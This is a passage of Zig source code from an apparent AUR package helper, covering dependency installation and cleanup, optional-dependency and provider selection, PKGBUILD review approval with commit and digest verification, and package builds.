            const failure_message = std.fmt.allocPrint(self.allocator, "Could not build AUR dependency {0f} required by the requested package. {1s} See the dependency build details.\n\nTechnical details: {2s}", .{ diagnostics.safe(dependency.package_name), diagnostics.cause(err), @errorName(err) }) catch null;
            defer if (failure_message) |message| self.allocator.free(message);
            self.raisePackageProgress(.aur_package_failed, dependency.package_name, 1, 1, failure_message orelse "Could not build a required AUR dependency. See the dependency build details.");
            return err;
        };
        defer package_builder.deinitArtifacts(self.allocator, artifacts);
        self.raisePackageProgress(.aur_build_done, dependency.package_name, 1, 1, "");
        if (artifacts.len == 0) {
            self.raisePackageProgress(.aur_package_failed, dependency.package_name, 1, 1, "The build for the requested package produced no matching package archive. Check the package() output and expected package names in the build details.");
            return error.NoBuiltPackages;
        }
        self.raisePackageProgress(.aur_install_start, dependency.package_name, 1, 1, "Installing AUR dependency");
        const install_paths = try artifactPaths(self.allocator, artifacts);
        defer self.allocator.free(install_paths);
        try self.alpm.install_local_packages(install_paths, .{ .alldeps = true, .needed = self.needed });
        self.raisePackageProgress(.aur_install_done, dependency.package_name, 1, 1, "");
        self.raisePackageProgress(.aur_package_completed, dependency.package_name, 1, 1, "");
    }

    fn installRepoPackages(self: *Self, names: []const []u8, flags: TransFlag) !void {
        const values: []const []const u8 = @ptrCast(names);
        try self.installRepoPackagesConst(values, flags);
    }

    fn installRepoPackagesConst(self: *Self, names: []const []const u8, flags: TransFlag) !void {
        var terminated: std.ArrayList([:0]const u8) = .empty;
        defer {
            for (terminated.items) |name| self.allocator.free(name);
            terminated.deinit(self.allocator);
        }
        for (names) |name| try terminated.append(self.allocator, try self.allocator.dupeSentinel(u8, name, 0));
        try self.alpm.install_packages(terminated.items, flags);
    }

    fn removeRepoPackages(self: *Self, names: []const []const u8, flags: TransFlag, keep_optional_dependencies: bool, confirmation: AlpmManager.RemovalConfirmation) !void {
        var terminated: std.ArrayList([:0]const u8) = .empty;
        defer {
            for (terminated.items) |name| self.allocator.free(name);
            terminated.deinit(self.allocator);
        }
        for (names) |name| try terminated.append(self.allocator, try self.allocator.dupeSentinel(u8, name, 0));
        try self.alpm.remove_packages_with_confirmation(terminated.items, flags, keep_optional_dependencies, confirmation);
    }

    /// Removes build-only dependencies after a build, keeping optional
    /// dependencies. Runs on both the success and failure paths. Only
    /// packages that are actually installed are targeted so a partially
    /// installed dependency set (for example after a failed dependency
    /// install) cannot abort the whole removal transaction. Best-effort:
    /// removal errors are swallowed so cleanup never masks the primary
    /// build result.
    fn removeBuildOnlyDependencies(
        self: *Self,
        package_name: []const u8,
        build_only: []const []const u8,
        current: usize,
        total: usize,
    ) void {
        if (self.use_isolated) return;
        if (build_only.len == 0) return;

        var installed: std.ArrayList([]const u8) = .empty;
        defer installed.deinit(self.allocator);
        for (build_only) |name| {
            const name_z = self.allocator.dupeSentinel(u8, name, 0) catch continue;
            const is_installed = self.alpm.is_package_installed(name_z);
            self.allocator.free(name_z);
            if (is_installed) installed.append(self.allocator, name) catch continue;
        }
        if (installed.items.len == 0) return;

        self.raisePackageProgress(.aur_cleanup_start, package_name, current, total, "Removing build-only dependencies");
        var recoverable_errors = self.alpm.dispatcher.beginRecoverableErrors("Could not remove the build-only dependencies. Review the remaining dependencies before removing them manually.");
        defer recoverable_errors.deinit();
        // Recurse like pacman -Rs so dependencies that came in with the
        // build-only packages and are needed by nothing else go too.
        self.removeRepoPackages(installed.items, .{ .recurse = true }, true, .already_approved) catch {};
        self.raisePackageProgress(.aur_cleanup_done, package_name, current, total, "");
    }

    fn selectOptionalDependencies(
        self: *Self,
        package_name: []const u8,
        info: *const PkgbuildInfo,
    ) ![][]const u8 {
        return self.selectOptionalDependencyValues(package_name, info.opt_depends orelse &.{});
    }

    fn selectOptionalDependencyValues(
        self: *Self,
        package_name: []const u8,
        raw_options: []const []const u8,
    ) ![][]const u8 {
        if (self.skip_optional_dependency_prompt) return self.allocator.alloc([]const u8, 0);
        if (raw_options.len == 0) return self.allocator.alloc([]const u8, 0);
        var options: std.ArrayList(events.ProviderOption) = .empty;
        defer options.deinit(self.allocator);
        for (raw_options) |raw| {
            const parsed = dependency_resolver.parseOptionalDependency(raw);
            if (!dependency_resolver.isValidPackageName(parsed.name)) continue;
            if (self.isDeclinedPackage(parsed.name)) continue;
            if (containsConst(self.ignore_packages, parsed.name)) continue;
            const name_z = try self.allocator.dupeSentinel(u8, parsed.name, 0);
            defer self.allocator.free(name_z);
            try options.append(self.allocator, .{
                .name = parsed.name,
                .description = parsed.description,
                .is_installed = self.alpm.is_package_installed(name_z),
            });
        }
        if (options.items.len == 0) return self.allocator.alloc([]const u8, 0);
        const question = try std.fmt.allocPrint(
            self.allocator,
            "Select optional dependencies for {s}",
            .{package_name},
        );
        defer self.allocator.free(question);
        const response = self.dispatcher.ask(.{
            .question_type = .select_optional_dependencies,
            .question = question,
            .options = options.items,
        });
        var selected: std.ArrayList([]const u8) = .empty;
        errdefer selected.deinit(self.allocator);
        for (response.selected_indices) |index| {
            if (index >= options.items.len or options.items[index].is_installed) continue;
            try selected.append(self.allocator, options.items[index].name);
        }
        return selected.toOwnedSlice(self.allocator);
    }

    fn installSelectedOptionalDependencies(self: *Self, parent: []const u8, selected: []const []const u8) anyerror!void {
        var repo_names: std.ArrayList([]const u8) = .empty;
        defer repo_names.deinit(self.allocator);
        var aur_names: std.ArrayList([]const u8) = .empty;
        defer aur_names.deinit(self.allocator);
        for (selected) |raw| {
            try self.checkCancelled();
            const parsed = dependency_resolver.parseOptionalDependency(raw);
            if (self.isDeclinedPackage(parsed.name)) continue;
            if (containsConst(self.ignore_packages, parsed.name)) continue;
            const name_z = try self.allocator.dupeSentinel(u8, parsed.name, 0);
            defer self.allocator.free(name_z);
            if (self.alpm.find_remote_satisfier_for_dependency(name_z)) |satisfier| {
                if (containsConst(self.ignore_packages, satisfier)) continue;
                if (!containsConst(repo_names.items, satisfier)) try repo_names.append(self.allocator, satisfier);
            } else |err| switch (err) {
                error.Cancelled, error.OutOfMemory => return err,
                else => if (!containsConst(aur_names.items, parsed.name)) try aur_names.append(self.allocator, parsed.name),
            }
        }
        if (repo_names.items.len > 0) {
            self.raiseBuildLine(parent, "Installing optional dependencies from repositories", false);
            var recoverable_errors = self.alpm.dispatcher.beginRecoverableErrors("Could not configure repository optional dependencies for the requested package.");
            defer recoverable_errors.deinit();
            if (self.installRepoPackagesConst(repo_names.items, .{})) |_| {
                for (repo_names.items) |name| {
                    const name_z = try self.allocator.dupeSentinel(u8, name, 0);
                    defer self.allocator.free(name_z);
                    self.alpm.update_package_reason(name_z, .Dependency) catch |err| switch (err) {
                        error.Cancelled, error.OutOfMemory => return err,
                        else => {},
                    };
                }
            } else |err| switch (err) {
                error.Cancelled, error.OutOfMemory => return err,
                else => {},
            }
        }
        const previous = self.skip_optional_dependency_prompt;
        self.skip_optional_dependency_prompt = true;
        defer self.skip_optional_dependency_prompt = previous;
        for (aur_names.items) |name| {
            try self.checkCancelled();
            self.installOptionalAurDependency(parent, name) catch |err| switch (err) {
                error.Cancelled, error.OutOfMemory => return err,
                else => continue,
            };
        }
    }

    fn installOptionalAurDependency(self: *Self, parent: []const u8, name: []const u8) anyerror!void {
        var returned_error: ?anyerror = null;
        const message = try trackReturnError(std.fmt.allocPrint(self.allocator, "Could not install optional dependency '{0f}' for '{1f}'. The primary package is installed. Retry this dependency separately if needed.", .{ diagnostics.safe(name), diagnostics.safe(parent) }), &returned_error);
        defer self.allocator.free(message);
        var recovery: operation_api.RecoverableErrors = .{ .message = message };
        var scope = OperationScope.init(self, .install, name);
        // The child owns the recovery policy; restoring the parent in finish()
        // leaves subsequent required work fatal. All nested backends inherit it.
        if (scope.operation) |*operation| operation.recoverable_errors = &recovery;
        scope.attach();
        defer scope.finish(.success);
        errdefer {
            const err = returned_error.?;
            if (scope.operation) |*operation| {
                operation.reportError(err, diagnostics.cause(err), "aur", null, false);
            } else if (err != error.Cancelled and err != error.OutOfMemory) {
                self.raiseBestEffortFailure(parent, message, err);
            }
            scope.finish(if (err == error.Cancelled) .cancelled else .failed);
        }
        const providers = try trackReturnError(self.aur_client.findProviders(name), &returned_error);
        defer rpc.deinitStrings(self.allocator, providers);
        const chosen = try trackReturnError(self.chooseProvider(name, providers), &returned_error) orelse return trackReturnError(error.OptionalDependencyProviderNotSelected, &returned_error);
        try trackReturnError(self.checkCancelled(), &returned_error);
        if (self.isDeclinedPackage(chosen)) return;
        try trackReturnError(self.installPackages(&.{chosen}), &returned_error);
        const chosen_z = try trackReturnError(self.allocator.dupeSentinel(u8, chosen, 0), &returned_error);
        defer self.allocator.free(chosen_z);
        try trackReturnError(self.alpm.update_package_reason(chosen_z, .Dependency), &returned_error);
    }

    fn chooseProvider(self: *Self, dependency: []const u8, provider_names: []const []u8) !?[]const u8 {
        if (provider_names.len == 0) return null;
        if (provider_names.len == 1) return provider_names[0];
        var options: std.ArrayList(events.ProviderOption) = .empty;
        defer options.deinit(self.allocator);
        for (provider_names) |name| {
            const name_z = try self.allocator.dupeSentinel(u8, name, 0);
            defer self.allocator.free(name_z);
            try options.append(self.allocator, .{
                .name = name,
                .description = "No Description",
                .is_installed = self.alpm.is_package_installed(name_z),
            });
        }
        const response = self.dispatcher.ask(.{
            .question_type = .select_provider,
            .question = "Select an AUR provider",
            .options = options.items,
            .dependency_name = dependency,
        });
        try self.checkCancelled();
        const index = if (response.selected_indices.len > 0) response.selected_indices[0] else 0;
        return if (index < provider_names.len) provider_names[index] else provider_names[0];
    }

    fn prepareRequiredPackageForBuild(self: *Self, name: []const u8, commit: ?[]const u8) !PreparedPackage {
        return self.preparePackageForBuild(name, commit) catch |err| {
            self.reportAvailabilityFailure(name, err);
            return err;
        };
    }

    fn preparePackageForBuild(
        self: *Self,
        package_name: []const u8,
        historical_commit: ?[]const u8,
    ) anyerror!PreparedPackage {
        if (self.preparation_diagnostic) |*diagnostic| diagnostic.deinit();
        self.preparation_diagnostic = null;
        try self.checkCancelled();
        const resolved_base = try self.resolvePkgbase(package_name);
        const package_base = try self.allocator.dupe(u8, resolved_base);
        errdefer self.allocator.free(package_base);
        const owned_name = try self.allocator.dupe(u8, package_name);
        errdefer self.allocator.free(owned_name);
        const cache_path = try self.cachePath(package_base);
        errdefer self.allocator.free(cache_path);
        const pkgbuild_path = try std.fs.path.join(self.allocator, &.{ cache_path, "PKGBUILD" });
        errdefer self.allocator.free(pkgbuild_path);

        const old_pkgbuild = std.Io.Dir.cwd().readFileAlloc(
            self.io(),
            pkgbuild_path,
            self.allocator,
            .limited(max_file_size),
        ) catch try self.allocator.alloc(u8, 0);
        errdefer self.allocator.free(old_pkgbuild);
        const previous_commit = self.readCheckoutCommit(cache_path) catch try self.allocator.alloc(u8, 0);
        errdefer self.allocator.free(previous_commit);

        const downloaded = if (historical_commit) |commit|
            try self.downloadPackageAtCommit(package_name, commit)
        else
            try self.downloadPackage(package_name);
        if (!downloaded) return error.DownloadFailed;

        const target_commit = try self.readCheckoutCommit(cache_path);
        errdefer self.allocator.free(target_commit);
        const new_pkgbuild = try std.Io.Dir.cwd().readFileAlloc(
            self.io(),
            pkgbuild_path,
            self.allocator,
            .limited(max_file_size),
        );
        errdefer self.allocator.free(new_pkgbuild);

        var info = try (pkgbuild_parser.PkgbuildParser{
            .allocator = self.allocator,
            .diagnostic = &self.preparation_diagnostic,
            .io = self.io(),
            .selected_package_name = package_name,
            .package_carch = self.shellybuild_config.build.carch,
        }).parser(pkgbuild_path);
        errdefer info.deinit(self.allocator);
        requireReviewInputs(self.allocator, self.io(), cache_path, &info) catch |err| {
            self.preparation_diagnostic = review_integrity.diagnoseFailure(self.allocator, self.io(), cache_path, new_pkgbuild, &.{info}, err) catch null;
            if (self.preparation_diagnostic) |diagnostic| if (self.dispatcher.operation) |operation|
                operation.reportError(err, diagnostic.message, "preparation", null, true);
            return err;
        };

        var validation_results = try validatePkgbuildInfo(self.allocator, self.io(), &info, cache_path, new_pkgbuild);
        errdefer validation_results.deinit(self.allocator);
        const digest = try reviewDigest(self.allocator, self.io(), cache_path, new_pkgbuild, &info);

        return .{
            .package_name = owned_name,
            .package_base = package_base,
            .cache_path = cache_path,
            .pkgbuild_path = pkgbuild_path,
            .previous_commit = previous_commit,
            .target_commit = target_commit,
            .old_pkgbuild = old_pkgbuild,
            .new_pkgbuild = new_pkgbuild,
            .digest = digest,
            .info = info,
            .validation_results = validation_results,
        };
    }

    fn requirePkgbuildApproval(self: *Self, prepared: *const PreparedPackage) !void {
        try self.checkCancelled();
        if (self.upgrade_reviews) |reviews| {
            if (reviews.declined.contains(prepared.package_base)) return error.PkgbuildReviewDeclined;
        }
        if (self.approved_pkgbuild_reviews.get(prepared.package_base)) |review| {
            if (std.mem.eql(u8, review.commit, prepared.target_commit) and
                std.mem.eql(u8, &review.digest, &prepared.digest)) return;
        }

        const findings = try prepared.validation_results.flatten(self.allocator);
        defer self.allocator.free(findings);
        const approved = try self.resolvePkgbuildApproval(self.pkgbuild_approval_handler, .{
            .package_name = prepared.package_name,
            .old_pkgbuild = prepared.old_pkgbuild,
            .new_pkgbuild = prepared.new_pkgbuild,
            .warnings = findings,
            .source_files = &prepared.info.local_source_contents,
        });
        try self.checkCancelled();
        if (!approved) {
            if (self.upgrade_reviews) |reviews| try reviews.decline(prepared.package_base);
            return error.PkgbuildReviewDeclined;
        }
        try self.rememberApprovedReview(
            prepared.package_base,
            prepared.target_commit,
            prepared.digest,
        );
    }

    fn resolvePkgbuildApproval(
        self: *Self,
        legacy_handler: ?PkgbuildApprovalHandler,
        request: PkgbuildDiffRequest,
    ) !bool {
        if (self.dispatcher.operation) |operation| {
            if (!operation.context.hasQuestionHandler()) {
                if (legacy_handler) |handler| return handler.function(handler.data, request);
                return error.MissingPkgbuildReviewHandler;
            }
            var source_files: std.ArrayList(operation_api.QuestionAttachment) = .empty;
            defer source_files.deinit(self.allocator);
            var source_iterator = request.source_files.iterator();
            while (source_iterator.next()) |entry| try source_files.append(self.allocator, .{
                .name = entry.key_ptr.*,
                .content = entry.value_ptr.*,
            });

            const review_findings = try self.allocator.alloc(operation_api.ReviewFinding, request.warnings.len);
            defer self.allocator.free(review_findings);
            for (request.warnings, review_findings) |finding, *review_finding| review_finding.* = .{
                .tool = finding.tool,
                .severity = switch (finding.severity) {
                    .info => .info,
                    .warning => .warning,
                    .critical => .critical,
                },
                .hook = finding.hook,
                .matched_line = finding.matched_line,
                .message = finding.message,
            };

            const prompt = try std.fmt.allocPrint(self.allocator, "Proceed with update to {s}?", .{request.package_name});
            defer self.allocator.free(prompt);

            var answer = try operation.ask(.{
                .kind = .review_changes,
                .prompt = prompt,
                .review = .{
                    .subject = request.package_name,
                    .old_content = request.old_pkgbuild,
                    .new_content = request.new_pkgbuild,
                    .findings = review_findings,
                    .related_files = source_files.items,
                },
                .default_response = if (request.warnings.len == 0) .accepted else .declined,
            });
            defer answer.deinit(self.allocator);
            switch (answer.response) {
                .accepted => return true,
                .declined => return false,
                else => {},
            }
        }
        if (legacy_handler) |handler| return handler.function(handler.data, request);
        return error.MissingPkgbuildReviewHandler;
    }

    fn rememberApprovedReview(
        self: *Self,
        package_base: []const u8,
        commit: []const u8,
        digest: [std.crypto.hash.sha2.Sha256.digest_length]u8,
    ) !void {
        if (self.approved_pkgbuild_reviews.fetchRemove(package_base)) |old| {
            self.allocator.free(old.key);
            self.allocator.free(old.value.commit);
        }
        const owned_base = try self.allocator.dupe(u8, package_base);
        errdefer self.allocator.free(owned_base);
        const owned_commit = try self.allocator.dupe(u8, commit);
        errdefer self.allocator.free(owned_commit);
        try self.approved_pkgbuild_reviews.put(owned_base, .{
            .commit = owned_commit,
            .digest = digest,
        });
    }

    fn readCheckoutCommit(self: *Self, cache_path: []const u8) ![]u8 {
        var result = try self.runAsInvokingUser(&.{ "git", "-C", cache_path, "rev-parse", "HEAD" }, null, null);
        defer result.deinit(self.allocator);
        if (result.exit_code != 0) return error.InvalidAurCheckout;
        const commit = std.mem.trim(u8, result.stdout, " \t\r\n");
        if (commit.len == 0) return error.InvalidAurCheckout;
        return self.allocator.dupe(u8, commit);
    }

    fn verifyPreparedPackage(self: *Self, prepared: *const PreparedPackage) !void {
        const commit = try self.readCheckoutCommit(prepared.cache_path);
        defer self.allocator.free(commit);
        if (!std.mem.eql(u8, commit, prepared.target_commit)) return error.ReviewedCheckoutChanged;
        const pkgbuild = try std.Io.Dir.cwd().readFileAlloc(
            self.io(),
            prepared.pkgbuild_path,
            self.allocator,
            .limited(max_file_size),
        );
        defer self.allocator.free(pkgbuild);
        const digest = try reviewDigest(self.allocator, self.io(), prepared.cache_path, pkgbuild, &prepared.info);
        if (!std.mem.eql(u8, &digest, &prepared.digest)) return error.ReviewedCheckoutChanged;
    }

    /// The only entry point from a prepared checkout into a package builder. Keeping the
    /// approval and integrity checks adjacent prevents callers from accidentally
    /// building content that was declined or changed after it was reviewed.
    fn buildPreparedPackage(
        self: *Self,
        prepared: *const PreparedPackage,
        requested_names: []const []const u8,
        historical: bool,
    ) ![]package_builder.BuildArtifact {
        const artifacts = self.buildPreparedPackageImpl(prepared, requested_names, historical) catch |err| {
            try self.checkCancelled();
            if (err == error.PkgbuildReviewDeclined) {
                if (self.upgrade_reviews) |reviews| try reviews.decline(prepared.package_base);
            }
            return err;
        };
        // an empty result keeps its own message. a partial one would install
        // fewer packages than requested and still report success.
        if (artifacts.len > 0) for (requested_names) |name| {
            if (!artifactsContain(artifacts, name)) {
                package_builder.deinitArtifacts(self.allocator, artifacts);
                return error.RequestedPackageNotBuilt;
            }
        };
        return artifacts;
    }

    fn buildPreparedPackageImpl(
        self: *Self,
        prepared: *const PreparedPackage,
        requested_names: []const []const u8,
        historical: bool,
    ) ![]package_builder.BuildArtifact {
        try self.requirePkgbuildApproval(prepared);
        try self.verifyPreparedPackage(prepared);
        if (self.use_chroot or self.makepkg_command != null) {
            if (!(try self.buildExternalPackage(prepared.package_name, prepared.cache_path)))
                return error.BuildFailed;
            const paths = try self.selectBuiltPackageFiles(prepared.cache_path, requested_names);
            defer builder.deinitPaths(self.allocator, paths);
            return artifactsFromPaths(self.allocator, paths, requested_names);
        }

        var standalone_context = operation_api.OperationContext.init(self.allocator, self.io());
        defer standalone_context.deinit();
        var standalone_operation: ?operation_api.Operation = null;
        var standalone_completion: operation_api.CompletionStatus = .failed;
        defer if (standalone_operation) |*active| active.finish(standalone_completion);
        const operation = self.dispatcher.operation orelse blk: {
            standalone_operation = standalone_context.begin(.{
                .backend = .aur,
                .kind = .build,
                .subject = prepared.package_name,
            });
            break :blk &standalone_operation.?;
        };
        // Historical (pinned, --no-overwrite)
        // builds keep the requested subset so assembling unrequested members
        // cannot collide with existing archives.
        var member_names: ?pkgbuild_parser.PackageNames = null;
        defer if (member_names) |*names| names.deinit(self.allocator);
        const build_names: []const []const u8 = if (historical)
            requested_names
        else blk: {
            member_names = try (pkgbuild_parser.PkgbuildParser{
                .allocator = self.allocator,
                .io = self.io(),
                .package_carch = self.shellybuild_config.build.carch,
            }).package_names_content(prepared.new_pkgbuild);
            break :blk member_names.?.items;
        };
        const package_builds = try self.allocator.alloc(PkgbuildInfo, build_names.len);
        var parsed_count: usize = 0;
        defer {
            for (package_builds[0..parsed_count]) |*package_build| package_build.deinit(self.allocator);
            self.allocator.free(package_builds);
        }
        for (build_names, package_builds) |member_name, *package_build| {
            package_build.* = try (pkgbuild_parser.PkgbuildParser{
                .allocator = self.allocator,
                .io = self.io(),
                .selected_package_name = member_name,
                .package_carch = self.shellybuild_config.build.carch,
            }).parser_content(prepared.new_pkgbuild, prepared.cache_path);
            parsed_count += 1;
        }
        var build_review = try package_builder.preparePkgbuildReview(
            self.allocator,
            self.io(),
            prepared.cache_path,
            prepared.new_pkgbuild,
            package_builds,
        );
        defer build_review.deinit();

        if (self.build_command) |command| {
            try self.ensureSourcePgpKeys(operation, prepared.package_name, package_builds);
            return self.buildPreparedPackageWithCommand(
                command,
                prepared,
                requested_names,
                historical,
                build_review.digest,
            );
        }

        const active_context = self.operation_context orelse operation.context;
        const work_directory = if (self.shellybuild_config.destinations.build) |build_root|
            try package_builder.uniqueWorkDirectory(
                self.allocator,
                self.io(),
                build_root,
                prepared.package_name,
            )
        else
            try self.allocator.dupe(u8, prepared.cache_path);
        defer self.allocator.free(work_directory);
        const package_build = try package_builder.PackageBuilder.init(
            self.allocator,
            package_builds,
            active_context,
            self.shellybuild_config.*,
            build_names,
            .{
                .run_check = !self.no_check,
                .overwrite = !historical,
                .clean_after_success = !historical,
                .build_all_members = !historical,
                .skip_source_pgp_verification = false,
                .sign = self.sign,
                .sign_key = self.sign_key,
                .start_directory = prepared.cache_path,
                .work_directory = work_directory,
                .package_destination = self.shellybuild_config.destinations.packages orelse prepared.cache_path,
                .source_destination = self.shellybuild_config.destinations.sources orelse prepared.cache_path,
                .log_destination = self.shellybuild_config.destinations.logs orelse prepared.cache_path,
                .pkgbuild_path = prepared.pkgbuild_path,
                .native_database = package_builder.BuildDatabase.fromManager(self.alpm, self.config_path),
                .reviewed_pkgbuild_digest = build_review.digest,
                .install_scripts = build_review.install_scripts,
                .reviewed_files = build_review.reviewed_files,
            },
            self.environ,
            self.io(),
        );
        defer package_build.deinit();
        const built_artifacts = try package_build.runWithOperation(operation);
        standalone_completion = .success;
        return try self.selectRequestedArtifacts(built_artifacts, requested_names);
    }

    /// Narrows a full split build's output to the transaction's requested
    /// members. Unrequested archives remain on disk as build byproducts,
    fn selectRequestedArtifacts(
        self: *Self,
        artifacts: []package_builder.BuildArtifact,
        requested_names: []const []const u8,
    ) ![]package_builder.BuildArtifact {
        defer self.allocator.free(artifacts);
        var count: usize = 0;
        for (artifacts) |artifact| {
            if (containsConst(requested_names, artifact.package_name)) count += 1;
        }
        const selected = try self.allocator.alloc(package_builder.BuildArtifact, count);
        var filled: usize = 0;
        errdefer {
            for (selected[0..filled]) |artifact| artifact.deinit(self.allocator);
            self.allocator.free(selected);
        }
        for (artifacts) |artifact| {
            if (containsConst(requested_names, artifact.package_name)) {
                selected[filled] = artifact;
                filled += 1;
            } else {
                artifact.deinit(self.allocator);
            }
        }
        return selected;
    }

    fn buildPreparedPackageWithCommand(
        self: *Self,
        command_path: []const u8,
        prepared: *const PreparedPackage,
        requested_names: []const []const u8,
        historical: bool,
        reviewed_digest: package_builder.pkgbuild_review.Digest,
    ) ![]package_builder.BuildArtifact {
        const digest_hex = std.fmt.bytesToHex(reviewed_digest, .lower);
        var arguments: std.ArrayList([]const u8) = .empty;
        defer arguments.deinit(self.allocator);
        try appendShellyBuildArguments(
            self.allocator,
            &arguments,
            prepared.pkgbuild_path,
            requested_names,
            &digest_hex,
            self.no_check,
            self.sign,
            self.sign_key,
            historical,
            self.use_isolated,
        );
        if (self.config_path) |path|
            try arguments.appendSlice(self.allocator, &.{ "--config", path });
        // AUR artifact selection reads the checkout; do not let a configured
        // standalone build destination redirect the coordinator's exports.
        if (self.use_isolated)
            try arguments.appendSlice(self.allocator, &.{ "--package-destination", prepared.cache_path });
        // sources share the cache, so ask the child what it built.
        var report_directory: ?[]u8 = null;
        defer if (report_directory) |directory| self.removeArtifactReportDirectory(directory);
        var report_path: ?[]u8 = null;
        defer if (report_path) |path| self.allocator.free(path);
        if (!self.use_isolated) {
            report_directory = try self.createArtifactReportDirectory();
            report_path = try std.fs.path.join(self.allocator, &.{ report_directory.?, "artifacts" });
            try arguments.appendSlice(self.allocator, &.{ "--artifact-report", report_path.? });
        }

        // The isolated child is a privileged coordinator. It drops privileges
        // for review and runs lifecycle functions only in the guest.
        var command = if (self.use_isolated)
            try builder.directCommand(self.allocator, command_path, arguments.items)
        else
            try builder.invokingUserCleanCommand(
                self.allocator,
                self.io(),
                self.environ,
                command_path,
                arguments.items,
            );
        defer command.deinit(self.allocator);
        var stream_context = BuildStreamContext{
            .manager = self,
            .package_name = prepared.package_name,
        };
        const exit_code = try builder.runStreamingWithEnvironmentOperation(
            self.allocator,
            self.io(),
            self.environ,
            command.asConst(),
            prepared.cache_path,
            null,
            .{ .function = forwardBuildLine, .data = &stream_context },
            self.dispatcher.operation,
        );
        if (exit_code != 0) return error.BuildFailed;

        if (report_path) |path| {
            // the folder is the user's, so read as them: a planted symlink
            // gets only their access and a fifo times out instead of hanging.
            var report = try self.runAsInvokingUser(&.{ "cat", "--", path }, null, 30);
            defer report.deinit(self.allocator);
            if (report.exit_code != 0) return error.InvalidArtifactReport;
            return artifactsFromReport(self.allocator, report.stdout, requested_names);
        }
        const paths = try self.selectBuiltPackageFiles(prepared.cache_path, requested_names);
        defer builder.deinitPaths(self.allocator, paths);
        return artifactsFromPaths(self.allocator, paths, requested_names);
    }

    /// user-owned so the unprivileged build child can write the report.
    fn createArtifactReportDirectory(self: *Self) ![]u8 {
        var result = try self.runAsInvokingUser(&.{ "mktemp", "-d", "-p", "/tmp", artifact_report_prefix["/tmp/".len..] ++ "XXXXXXXXXX" }, null, null);
        defer result.deinit(self.allocator);
        if (result.exit_code != 0) return error.CallerOperationFailed;
        const directory = std.mem.trim(u8, result.stdout, " \t\r\n");
        // rm -rf runs on this path later, so accept only mktemp's own folder.
        if (!isArtifactReportDirectory(directory)) return error.CallerOperationFailed;
        return self.allocator.dupe(u8, directory);
    }

    fn removeArtifactReportDirectory(self: *Self, directory: []u8) void {
        defer self.allocator.free(directory);
        var result = self.runAsInvokingUser(&.{ "rm", "-rf", "--", directory }, null, null) catch return;
        result.deinit(self.allocator);
    }

    fn ensureSourcePgpKeys(
        self: *Self,
        operation: *const operation_api.Operation,
        package_name: []const u8,
        package_builds: []const PkgbuildInfo,
    ) !void {
        var fingerprints: std.ArrayList([]const u8) = .empty;
        defer fingerprints.deinit(self.allocator);
        for (package_builds) |package_build|
            if (package_build.valid_pgp_keys) |keys|
                try fingerprints.appendSlice(self.allocator, keys);
        if (fingerprints.items.len == 0) return;

        try source_pgp_keyring.ensurePinnedKeys(
            self.allocator,
            operation,
            package_name,
            fingerprints.items,
            .{
                .context = self,
                .contains = sourcePgpKeyExists,
                .receive = receiveSourcePgpKey,
            },
        );
    }

    fn sourcePgpKeyExists(data: ?*anyopaque, fingerprint: []const u8) !bool {
        const self: *Self = @ptrCast(@alignCast(data.?));
        var result = try self.runAsInvokingUser(&.{
            "/usr/bin/gpg",
            "--batch",
            "--no-tty",
            "--list-keys",
            fingerprint,
        }, null, 30);
        defer result.deinit(self.allocator);
        return result.exit_code == 0;
    }

    fn receiveSourcePgpKey(data: ?*anyopaque, fingerprint: []const u8) !bool {
        const self: *Self = @ptrCast(@alignCast(data.?));
        const command = self.build_command orelse return false;
        var result = try self.runAsInvokingUser(&.{
            command,
            "keyring",
            "recv",
            "--user",
            "--no-confirm",
            fingerprint,
        }, null, 120);
        defer result.deinit(self.allocator);
        return result.exit_code == 0;
    }

    fn resolvePreparedDependencies(
        self: *Self,
        prepared: *PreparedPackage,
        selected_package_names: []const []const u8,
    ) !void {
        if (prepared.dependency_metadata != null) return;
        const generated = try self.generateReviewedDependencySrcinfo(prepared);
        defer self.allocator.free(generated);
        prepared.dependency_metadata = try srcinfo.parseDependencyMetadata(
            self.allocator,
            self.io(),
            generated,
            selected_package_names,
            self.shellybuild_config.build.carch,
        );
    }

    /// Evaluates the already-approved PKGBUILD without running source or
    /// version preparation: dependencies are not installed yet. The external
    /// form returns metadata on stdout without modifying the checkout.
    fn generateReviewedDependencySrcinfo(self: *Self, prepared: *PreparedPackage) ![]u8 {
        return self.generateReviewedSrcinfoUsing(prepared, .dependencies, generateReviewedSrcinfoWithCommand);
    }

    const SrcinfoPurpose = enum { dependencies, refresh_version };

    fn generateReviewedSrcinfoUsing(self: *Self, prepared: *PreparedPackage, purpose: SrcinfoPurpose, comptime run_command: anytype) ![]u8 {
        if (prepared.target_commit.len != 0) {
            try self.verifyPreparedPackage(prepared);
        } else {
            const current = try std.Io.Dir.cwd().readFileAlloc(
                self.io(),
                prepared.pkgbuild_path,
                self.allocator,
                .limited(max_file_size),
            );
            defer self.allocator.free(current);
            const digest = try reviewDigest(
                self.allocator,
                self.io(),
                prepared.cache_path,
                current,
                &prepared.info,
            );
            if (!std.mem.eql(u8, &digest, &prepared.digest))
                return error.ReviewedPkgbuildChanged;
        }
        var names = try (pkgbuild_parser.PkgbuildParser{
            .allocator = self.allocator,
            .io = self.io(),
            .package_carch = self.shellybuild_config.build.carch,
        }).package_names_content(prepared.new_pkgbuild);
        defer names.deinit(self.allocator);

        const package_builds = try self.allocator.alloc(PkgbuildInfo, names.items.len);
        var parsed_count: usize = 0;
        defer {
            for (package_builds[0..parsed_count]) |*package_build| package_build.deinit(self.allocator);
            self.allocator.free(package_builds);
        }
        for (names.items, package_builds) |name, *package_build| {
            package_build.* = try (pkgbuild_parser.PkgbuildParser{
                .allocator = self.allocator,
                .io = self.io(),
                .selected_package_name = name,
                .package_carch = self.shellybuild_config.build.carch,
            }).parser_content(prepared.new_pkgbuild, prepared.cache_path);
            parsed_count += 1;
        }
        var review = try package_builder.preparePkgbuildReview(
            self.allocator,
            self.io(),
            prepared.cache_path,
            prepared.new_pkgbuild,
            package_builds,
        );
        defer review.deinit();

        const generated = if (self.build_command) |command_path|
            try run_command(self, command_path, prepared, review.digest, purpose)
        else
            try self.generateReviewedSrcinfoInProcess(prepared, package_builds, names.items, &review, purpose);
        errdefer self.allocator.free(generated);
        switch (purpose) {
            .dependencies => {
                // Planning cannot accept even a controlled pkgver edit: no
                // lifecycle function should run before dependencies exist.
                try review.verifyCurrent(self.allocator, self.io(), prepared.pkgbuild_path, prepared.cache_path);
                if (prepared.target_commit.len != 0) try self.verifyPreparedPackage(prepared);
            },
            .refresh_version => try self.reconcilePreparedPkgver(prepared, &review, names.items),
        }
        return generated;
    }

